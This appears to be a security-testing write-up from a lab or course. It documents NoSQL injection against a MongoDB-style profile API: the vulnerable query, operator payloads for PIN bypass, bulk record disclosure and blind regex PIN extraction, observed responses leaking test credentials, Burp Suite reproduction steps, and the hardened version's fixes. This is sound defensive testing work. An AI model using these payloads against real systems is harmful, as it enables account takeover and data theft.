# 03 — NoSQL injection testing

The profile endpoints query a document store (MongoDB-style). Because the raw
JSON values become the query filter, a JSON **object** is interpreted as a query
**operator** instead of a value. Payload list:
[`../scripts/payloads/nosqli.json`](../scripts/payloads/nosqli.json).
Automated with [`../scripts/test_nosqli.py`](../scripts/test_nosqli.py).

## Root cause

```python
doc = profiles.find_one({"username": data.get("username"),
                         "pin": data.get("pin")})
```

If `pin` arrives as `{"$ne": ""}` it is passed straight through as a
"not-equal" operator, so the comparison matches any record.

---

## NoSQLi-1 — PIN bypass via operators

**Endpoint:** `POST /api/v1/profile/login`

**Payload**
```json
{ "username": "admin", "pin": { "$ne": "" } }
```
**Observed** (`200 OK`)
```json
{"message": "profile unlocked",
 "profile": {"username": "admin", "pin": "9931", "plan": "enterprise",
             "api_key": "FT-ADMIN-7f3c9e", "weight_kg": 82}}
```
`{"username": {"$ne": ""}, "pin": {"$ne": ""}}` logs in without a username too,
and leaks the admin API key.

---

## NoSQLi-2 — Mass document disclosure

**Endpoint:** `POST /api/v1/profile/search`

**Payload**
```json
{ "filter": { "username": { "$ne": "" } } }
```
Returns **all 4** profile documents, each including `pin` and `api_key`.

---

## NoSQLi-3 — Blind extraction via `$regex`

**Endpoint:** `POST /api/v1/profile/login`

Even when the PIN is not echoed, `$regex` turns the login into an oracle.
Anchoring one digit at a time recovers the secret:
```
{"username":"admin","pin":{"$regex":"^9"}}  -> 200 unlocked
{"username":"admin","pin":{"$regex":"^99"}} -> 200 unlocked
...
[+] Recovered admin PIN via blind regex: '9931'
```

---

## Reproduce in Burp Suite

**Repeater** — send `POST /api/v1/profile/login` with body
`{"username":"admin","pin":{"$ne":""}}` and confirm `200` + `"profile"`.

**Intruder** — the operator objects in
[`../scripts/payloads/nosqli.json`](../scripts/payloads/nosqli.json)
(`{"$ne":""}`, `{"$gt":""}`, `{"$regex":"^9"}`, …) are the payloads. For the
blind regex test, iterate `^0`…`^9` and watch for the `200`/`401` change.

## Hardened result (v2)

v2 rejects any value that is not a plain string (killing `{"$ne": ...}`),
validates the PIN against `^[0-9]{4}$`, uses explicit `{"$eq": ...}` filters, and
returns only `username` + `plan`. All payloads above return `400`. See
[`week-6-report.md`](week-6-report.md) F-05–F-07, F-10.
